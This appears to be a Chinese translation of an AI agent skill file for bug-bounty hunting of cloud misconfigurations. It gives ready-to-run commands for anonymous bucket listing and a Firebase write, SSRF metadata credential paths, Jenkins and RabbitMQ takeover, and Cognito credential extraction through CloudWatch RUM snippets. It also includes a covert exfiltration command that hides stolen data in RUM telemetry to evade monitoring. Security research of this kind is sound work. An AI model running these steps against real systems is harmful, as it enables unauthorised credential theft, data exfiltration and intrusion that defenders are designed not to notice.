---
name: hunt-cloud-misconfig
description: "Hunt cloud / infrastructure misconfigurations. AWS: public S3 buckets (s3:GetObject anonymous), permissive bucket policies (PutObjectAcl public-write), exposed CloudFront origin, public Lambda function URL, public RDS snapshot, IAM credentials in JS bundles, AWS metadata accessible via SSRF. GCP: public GCS buckets, exposed Cloud Run services, leaked service account JSON. Azure: public blob containers, exposed Function App. (Kubernetes/Docker exposure is owned by hunt-k8s; CI/CD pipeline attacks by hunt-cicd; post-credential IAM escalation by cloud-iam-deep.) Detection: targeted dorking, certificate transparency, JS bundle secret extraction, port scan for known service ports. Validate: actual data read / write / RCE. Use when hunting cloud-native storage and compute misconfig (S3/GCS/Blob, IMDS-via-SSRF, serverless, public managed services)."
sources: hackerone_public, public_research
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-cloud-misconfig/SKILL.md](../../../../skills/hunt-cloud-misconfig/SKILL.md)

## 16. 云 / 基础设施配置错误

### S3 / GCS / Azure Blob

```bash
# S3 listing
curl -s "https://TARGET-NAME.s3.amazonaws.com/?max-keys=10"
aws s3 ls s3://target-bucket-name --no-sign-request

# Try common bucket names
for name in target target-backup target-assets target-prod target-staging; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done

# Firebase open rules
curl -s "https://TARGET-APP.firebaseio.com/.json"   # read
curl -s -X PUT "https://TARGET-APP.firebaseio.com/test.json" -d '"pwned"'  # write
```

### EC2 元数据（经由 SSRF）

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/  # role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME  # keys
```

### 暴露的管理面板

```
/jenkins  /grafana  /kibana  /elasticsearch  /swagger-ui.html
/phpMyAdmin  /.env  /config.json  /api-docs  /server-status
```

---

### Jenkins SSO 限制失效 → 脚本控制台 RCE

暴露的 Jenkins 若接受任意个人 Google/OAuth 账户认证（缺少组织域限制），就意味着完全失陷：登录后，`/script`（Groovy 控制台）= RCE，`/credentials` + `/scriptText` = 存储的 API token 和源代码泄露。已披露：reports/231460。

### 暴露的消息代理（RabbitMQ / AMQP）使用默认凭据

探测 RabbitMQ 管理界面（`http://TARGET:15672/`，API `:15672/api/overview`）和 AMQP `:5672`；尝试默认 `guest:guest`（当 `loopback_users` 配置错误时可在非 localhost 生效）→ 读取队列/消息、枚举 vhost、管理插件管理员。已披露：reports/753602。

## 本地验证工具链

用于在触碰真实云之前/取而代之，对本地 AWS 模拟环境测试云配置错误发现项：

```bash
# LocalStack 3.0 community (pin the version — 4.x requires a Pro license)
docker run -d --name lab-localstack -p 14566:4566 localstack/localstack:3.0

# awscli ≥ 2.30 + LocalStack 3.0 incompatibility workaround (x-amz-trailer header):
export AWS_REQUEST_CHECKSUM_CALCULATION=when_required
export AWS_RESPONSE_CHECKSUM_VALIDATION=when_required
export AWS_ENDPOINT_URL=http://localhost:14566
export AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test AWS_DEFAULT_REGION=us-east-1
```

缺少这些环境变量时，`aws s3 cp/sync` 会以 `InvalidRequest` 失败。请为团队记录这一点。完整可复现流程见 `docs/verification/phase2j-cloud-localstack.md`。

---

## CloudWatch RUM 武器化（2024-2026 攻击面）

AWS CloudWatch RUM（Real-User Monitoring）是 2021 年末推出的客户端遥测服务。客户在其页面中嵌入一段 JS 片段，将性能/错误事件发送到 `dataplane.rum.<region>.amazonaws.com`。该片段的 `AppMonitor` 配置包含 `identityPoolId`（Cognito）和 `guestRoleArn`（IAM 角色）——两者**按设计就是公开的**。IAM 角色策略是安全边界，当开发者将其配置得比文档规定的最小权限（对 AppMonitor ARN 的 `rum:PutRumEvents`）更宽时，整个池就变成 `cloud-iam-deep` → Cognito Identity Pool 链中所述的未认证 AWS 凭据自动贩卖机。

### 检测 — JS 包指纹

**片段风格（最常见，嵌入在 `<head>` 中）：**

```javascript
(function(n,i,v,r,s,c,x,z){...})(
  'cwr',
  '00000000-0000-0000-0000-000000000000',                       // applicationId (UUID)
  '1.0.0',
  'us-east-1',
  'https://client.rum.us-east-1.amazonaws.com/1.x/cwr.js',
  {
    sessionSampleRate: 1,
    guestRoleArn: "arn:aws:iam::123456789012:role/RUM-Monitor-...-Unauth",
    identityPoolId: "us-east-1:abcd1234-...",
    endpoint: "https://dataplane.rum.us-east-1.amazonaws.com",
    telemetries: ["errors","performance","http"]
  }
);
```

**NPM 风格（aws-rum-web 包）：**

```javascript
import { AwsRum, AwsRumConfig } from 'aws-rum-web';
const config: AwsRumConfig = { identityPoolId, endpoint, guestRoleArn, ... };
const awsRum = new AwsRum(APPLICATION_ID, '1.0.0', AWS_REGION, config);
```

### 用于侦察的正则集

```bash
# Detect RUM init
grep -REn "cwr\(['\"]init['\"]|from\s+['\"]aws-rum-web['\"]|new\s+AwsRum\(" .

# Extract applicationId (UUID v4)
grep -ErohE "applicationId['\"]?\s*[:=]\s*['\"]([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})['\"]" .

# Extract identityPoolId (region:UUID)
grep -ErohE "identityPoolId['\"]?\s*[:=]\s*['\"]([a-z]{2}-[a-z]+-[0-9]+:[0-9a-f-]{36})['\"]" .

# Extract guestRoleArn (leaks AWS account ID + role name)
grep -ErohE "guestRoleArn['\"]?\s*[:=]\s*['\"]arn:aws:iam::[0-9]{12}:role/[A-Za-z0-9._/-]+['\"]" .

# Endpoint reveals region
grep -ErohE "dataplane\.rum\.[a-z0-9-]+\.amazonaws\.com" .
```

### 攻击链

**链 A — 凭据提取（当 guestRole 权限过高时为 Critical）。** 一旦从页面中提取出 `identityPoolId`，任何人都可以运行：

```bash
aws cognito-identity get-id \
  --identity-pool-id "us-east-1:abcd1234-..." \
  --region us-east-1 --no-sign-request
aws cognito-identity get-credentials-for-identity \
  --identity-id "us-east-1:<returned-uuid>" \
  --region us-east-1 --no-sign-request
# → STS creds; export and:
aws sts get-caller-identity        # confirm role
aws s3 ls; aws dynamodb list-tables; aws lambda list-functions; aws ssm describe-parameters; aws secretsmanager list-secrets
# Automate: pacu / enumerate-iam.py
```

完整链记录于 `cloud-iam-deep` → Cognito Identity Pool 未认证链。RUM 是常见的嵌入场景之一。

**链 B — 遥测端点隐蔽外带。** `dataplane.rum.<region>.amazonaws.com` 是**每个企业允许列表都包含的 AWS 自有域名**。`PutRumEvents` payload 接受任意 `userDetails` 和 `customEvents` 字符串字段：

```bash
aws rum put-rum-events \
  --id $(uuidgen) \
  --app-monitor-details '{"id":"<appId>","version":"1.0.0"}' \
  --user-details '{"userId":"EXFIL_PAYLOAD_HERE","sessionId":"<session>"}' \
  --rum-events '[{"id":"'$(uuidgen)'","timestamp":'$(date +%s)',"type":"com.amazon.rum.custom_event","details":"{\"exfil\":\"<base64 of stolen data>\"}"}]' \
  --endpoint-url "https://dataplane.rum.us-east-1.amazonaws.com" \
  --region us-east-1
```

监控出站流量的防御者看到的是发往已知良好 AWS 主机名的流量；DLP 不会解析其 JSON 请求体；SIEM 规则通常不会摄取客户 RUM 遥测数据。

**链 C — 通过片段源投毒实现 DOM 注入。** 许多客户要么在自己的 CDN 上自托管 `cwr.js`（`assets.target.com/cwr.js`），要么打包 `aws-rum-web` 并从 `static.target.com/main.<hash>.js` 提供。对 JS 主机的子域名接管或供应链入侵（针对 `aws-rum-webb` 的 npm 仿冒包）可在每次页面加载时实现持久 JS 执行，并享有 `aws-rum-web` SDK 的信任——包括其已获得的 Cognito 权限。

**链 D — 遥测注入 / 仪表盘投毒。** 拥有公开的 `identityPoolId` + `applicationId` 后，外部攻击者可以洪泛 `PutRumEvents` 制造虚假错误峰值（淹没真实告警），向页面 URL 遥测中注入 XSS payload（在 SOC 分析师查看 CloudWatch 仪表盘时触发），并抬高计费 RUM 事件数量（财务型 DoS）。

### 严重性评分标准

| 发现项                                                                                    | 严重性                       | 理由                           |
| ----------------------------------------------------------------------------------------- | ---------------------------- | ------------------------------ |
| `guestRoleArn` 在多个服务上带 `*:*` 或通配符                                              | **Critical** (9.1+)          | 匿名获得完整 AWS 访问权限      |
| 生产资源上的 `guestRoleArn` 带 `s3:*`、`dynamodb:*`、`secretsmanager:*`、`lambda:Invoke*` | **High** (7.5-8.8)           | 视资源而定，数据外带 / RCE     |
| `guestRoleArn` 带 `cognito-identity:*` 或 `iam:PassRole`                                  | **High** (8.0)               | 权限提升原语                   |
| `guestRoleArn` 仅带 `rum:PutRumEvents` + 限定到端点的资源                                 | **Informational**            | 文档化的预期配置               |
| RUM `userDetails` 将 PII 记录进可在 CloudWatch 控制台查看的事件                           | **Medium** (5.3-6.5)         | 通过仪表盘共享导致敏感数据暴露 |
| RUM AppMonitor 接受来自任意互联网源的 `PutRumEvents`（遥测注入）                          | **Low-Medium** (4.3)         | 仪表盘投毒、告警规避、计费 DoS |
| 可被接管的子域名上自托管的 `cwr.js`                                                       | **Critical** (9.8)（成链时） | 跨每个客户页面的持久存储型 XSS |

### 已披露案例 / 权威分析文章

截至 2026-05，尚无专门分配给 AWS RUM 的 CVE。该攻击类别已在研究中被记录，但针对 RUM 的具名漏洞赏金支付在公开 hacktivity 中很少见。该模式是“通过嵌入式 SDK 造成 Cognito identity pool 权限过高”——RUM 是常见的嵌入载体之一。

- **Andres Riancho —《Misconfigured Cognito Identity Pools》（2020/2023）**：确立该攻击类别。[andresriancho.com](https://andresriancho.com/identity-pools-and-the-default-iam-role-trap/)
- **Rhino Security Labs — Pacu `cognito__enum_identity_pools`**：自动化链 A 的生产级工具。[github.com/RhinoSecurityLabs/pacu](https://github.com/RhinoSecurityLabs/pacu)
- **NotSoSecure / Claranet —《Exploiting weak configurations in Amazon Cognito》（2023 年 11 月）**：明确指出 RUM 是三种常泄露 pool ID 的 SDK 之一。[notsosecure.com](https://www.notsosecure.com/exploiting-weak-configurations-in-amazon-cognito/)
- **HackTricks Cloud — `aws-cognito-unauthenticated-enum`**：权威 playbook。[cloud.hacktricks.wiki](https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-unauthenticated-enum-access/aws-cognito-unauthenticated-enum.html)
- **Datadog Security Labs —《Following AWS Logs Backwards: Cognito Identity Pool Abuse》（2024）**：展示真实滥用率的遥测数据。[securitylabs.datadoghq.com](https://securitylabs.datadoghq.com/articles/abusing-aws-cognito-misconfigurations/)
- **aws-observability/aws-rum-web GitHub issue #213、#404**：关于捆绑片段安全模型的社区讨论。[github.com/aws-observability/aws-rum-web](https://github.com/aws-observability/aws-rum-web/issues)

### 验证清单（报告之前）

1. 从页面源码中提取 `identityPoolId`。
2. 确认该池允许未认证身份（`get-id` 无需认证即可成功）。
3. 确认 `get-credentials-for-identity` 返回 STS 凭据。
4. 运行 `aws sts get-caller-identity`，并**截图角色 ARN**。
5. 运行 `enumerate-iam` / Pacu `iam__enum_permissions`——捕获**至少一个超出 `rum:PutRumEvents` 的允许操作**。没有这一点，该发现项仅为 Informational。
6. 针对真实资源演示至少一次读取/列举（S3 桶列举、DynamoDB 扫描、Lambda 调用）。
7. 即使被允许也**不要**修改/删除数据——仅做只读 PoC。

---

## 相关技能与链

- **`hunt-subdomain`**：指向已删除桶的陈旧 CNAME 是接管的金矿。链原语：云配置错误（S3 公开/已删除）+ `hunt-subdomain` → 无人认领的 CNAME 指向桶 → `assets.target.com` 接管。
- **`cloud-iam-deep`**：公开桶中泄露的 SA JSON / AWS 密钥只是漏洞的一半。链原语：公开 S3 + `.env` 中泄露的 AWS 密钥 → `cloud-iam-deep` 枚举 → 跨服务 `iam:PassRole` 提权。
- **`hunt-ssrf`**：元数据服务只能从 VPC 内部访问；SSRF 是桥梁。链原语：SSRF + 云配置错误（IMDSv1 仍然启用）→ 实例角色密钥 → 读取 S3/RDS 数据。
- **`supply-chain-attack-recon`**：暴露的 CI/CD 端点和 SBOM 会泄露内部包名。链原语：暴露的 Jenkins/GitLab + 内部包名泄露 → npm/PyPI 依赖混淆发布 → CI 构建失陷。
- **`security-arsenal`**：加载 Cloud Bucket Wordlist（target-prod / target-backup / target-staging 排列）和 Admin-Panel Path List 以快速枚举。
- **`triage-validation`**：应用 Unique-Marker 闸门：任何“可写桶”声明都需要写入一个唯一标记文件，并在提交报告前从干净会话中读回。
